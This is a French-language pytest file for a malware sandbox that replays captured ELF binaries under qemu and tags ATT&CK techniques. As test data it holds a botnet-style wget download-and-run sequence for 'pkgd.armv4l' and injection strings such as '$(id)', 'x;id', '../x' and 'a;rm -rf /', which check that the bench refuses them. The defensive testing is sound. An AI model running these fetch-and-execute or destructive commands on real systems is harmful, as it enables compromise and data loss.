# SPDX-License-Identifier: LicenseRef-CMSD-1.0
# Copyright (c) 2026 CyberMind — Gérald Kerma <devel@cybermind.fr>
# Source-Disclosed License — All rights reserved except as expressly granted.
# See LICENCE-CMSD-1.0.md for terms.
"""#4574, 0.9.2 : copies ELF déposées rejouées sous qemu, persistance des binaires système, débit /min borné."""
import hashlib
from pathlib import Path

from sas_banc import analyste, diff
from sas_banc.clone import ErreurBanc, verifier_fichier
from sas_banc import passage
from sas_banc.passage import RELANCES_MAX, arch_elf, choisir_relances

CTL = Path(__file__).resolve().parents[1] / "sbin" / "secubox-sas-bancctl"


def _elf(machine: int, le: bool = True, corps: bytes = b"") -> bytes:
    h = bytearray(b"\x7fELF" + bytes([2, 1 if le else 2]) + bytes(12))
    h += machine.to_bytes(2, "little" if le else "big")
    return bytes(h) + corps


def test_arch_elf():
    assert arch_elf(_elf(183)) == "aarch64"
    assert arch_elf(_elf(40)) == "arm"
    assert arch_elf(_elf(8, le=True)) == "mipsel"
    assert arch_elf(_elf(8, le=False)) == "mips"
    assert arch_elf(_elf(62)) == "x86_64"
    assert arch_elf(_elf(20)) is None          # ppc : pas d'émulateur au banc
    assert arch_elf(b"#!/bin/sh\n") is None


def test_choisir_relances_distinctes_sans_echantillon():
    a, b, c = _elf(183, corps=b"a"), _elf(183, corps=b"b"), _elf(40, corps=b"c")
    ech = hashlib.sha256(a).hexdigest()
    elfs = {"/tmp/.udevd_cache": b, "/tmp/copie": b, "/tmp/bot": a, "/tmp/z": c, "/tmp/zz": _elf(99)}
    choix = choisir_relances(elfs, {ech})
    assert [x[0] for x in choix] == ["/tmp/.udevd_cache", "/tmp/z"]
    assert len(choix) <= RELANCES_MAX
    assert choisir_relances({"/tmp/bot": a}, {ech}) == []


def test_fichier_borne():
    assert verifier_fichier("r1") == "r1"
    for f in ("r3", "../x", "x;id", ""):
        try:
            verifier_fichier(f)
            assert False, f
        except ErreurBanc:
            pass


def test_ctl_fichier_jamais_interpole():
    t = CTL.read_text()
    assert 'case "$f" in r1|r2|s1) ;; *) usage ;; esac' in t
    assert '/tmp/banc\' "$f"' in t
    assert '-strace $TRACE_ENFANTS "/tmp/banc/$f"' in t


def test_persistance_binaires_systeme():
    assert diff.persistant("/lib/systemd/systemd-journald")
    assert diff.persistant("/usr/bin/x")
    assert not diff.persistant("/tmp/.udevd_cache")


def test_masquerading_et_debit():
    r = {"duree": 90, "fichiers": [{"zone": "rootfs", "chemin": "/lib/systemd/systemd-journald"},
                                   {"zone": "tmpfs", "chemin": "/tmp/.udevd_cache"}],
         "contacts_total": 1, "chronologie": {"debut": 0, "paquets": [4]}}
    a = analyste.analyser(r, None, kb={"version": "t", "exploits": []}, kev=None)
    ids = {t["id"] for t in a["techniques"]}
    assert "T1036.005" in ids and "T1564.001" in ids
    assert a["mesures"]["cibles_min"] <= 1


def test_ctl_relance_argv(tmp_path):
    from tests.test_racine_traces_4574 import NOM, _ctl
    a = _ctl(tmp_path, "executer", NOM, "aarch64", "racine", "r1").stdout.splitlines()
    assert a[-1] == "/tmp/banc/r1" and "/usr/bin/qemu-aarch64-static" in a
    for v in (["executer", NOM, "sh", "racine", "r1"], ["executer", NOM, "arm", "racine", "r3"],
              ["deposer", NOM, "x"], ["deposer", NOM, "../r1"]):
        assert _ctl(tmp_path, *v).returncode == 2, v
    assert _ctl(tmp_path, "deposer", NOM, "r2").returncode == 0


def test_clore_tolere_un_ctl_root():
    """Revue terrain 09/12 : kill d'un sudo root ⇒ PermissionError ; _clore ne lève jamais."""
    import subprocess
    from sas_banc import passage

    class P:
        stdin = stdout = stderr = None
        returncode = 0

        def kill(self):
            raise PermissionError(1, "Operation not permitted")

        def wait(self, timeout=None):
            raise subprocess.TimeoutExpired("sudo", timeout)

    passage._clore(P())
    passage._signaler(P())


def test_argument_session_0_11_3():
    cmds = ["wget -O /dev/shm/pkgd.armv4l http://x:8085/pkgd.armv4l",
            "cd /dev/shm; (./pkgd.armv4l TelnetAxisV2 >/dev/shm/.ol.log 2>&1; echo RC:$? >>/dev/shm/.ol.log)"]
    assert passage.argument_session("/run/pkgd.armv4l", cmds) == "TelnetAxisV2"
    assert passage.argument_session("/run/pkgd.mips", cmds) is None
    assert passage.argument_session("/tmp/x", ["./x $(id)"]) is None          # jamais une substitution
    assert passage.argument_session("/tmp/x", ["./x a;rm -rf /"]) == "a"
    for c in ("./x `id`", "./x a>b", "cp x sauvegarde", "rm x autre", "chmod 777 x y", "wget -O x http://h/x"):
        assert passage.argument_session("/tmp/x", [c]) in (None, "a"), c
    assert passage.argument_session("/tmp/x", ["cp x sauvegarde", "cd /tmp && x go"]) == "go"


def test_ctl_relance_argument(tmp_path):
    from tests.test_racine_traces_4574 import NOM, _ctl
    a = _ctl(tmp_path, "executer", NOM, "arm", "racine", "r1", "TelnetAxisV2").stdout.splitlines()
    assert a[-2:] == ["/tmp/banc/r1", "TelnetAxisV2"]
    for v in (["executer", NOM, "arm", "racine", "r1", "a b"], ["executer", NOM, "arm", "racine", "r1", "$(id)"],
              ["executer", NOM, "arm", "racine", "r1", "x" * 33], ["executer", NOM, "arm", "racine", "r1", ""],
              ["executer", NOM, "sh", "racine", "r1", "a"], ["executer", NOM, "arm", "racine", "r1", "a", "b"]):
        assert _ctl(tmp_path, *v).returncode == 2, v


def test_sortie_collee_au_write_trace():
    from sas_banc import rejeu as rj
    t = ('5 write(1,0x407f8150,60)-rwxrwxrwx    1 1000  1000  234988 Dec  9 07:01 /tmp/pkgd.armv4l\n'
         ' = 60\n5 exit_group(0)\nsortie normale\n')
    s, n = rj.separer_strace(t)
    assert rj.separer_strace("5 write(1,0x40,3) = 3\n") == ("", 1)
    assert rj.separer_strace("5 write(1,0x40,3)abc = 3\n") == ("abc\n", 1)
    assert s == "-rwxrwxrwx    1 1000  1000  234988 Dec  9 07:01 /tmp/pkgd.armv4l\nsortie normale\n" and n == 3
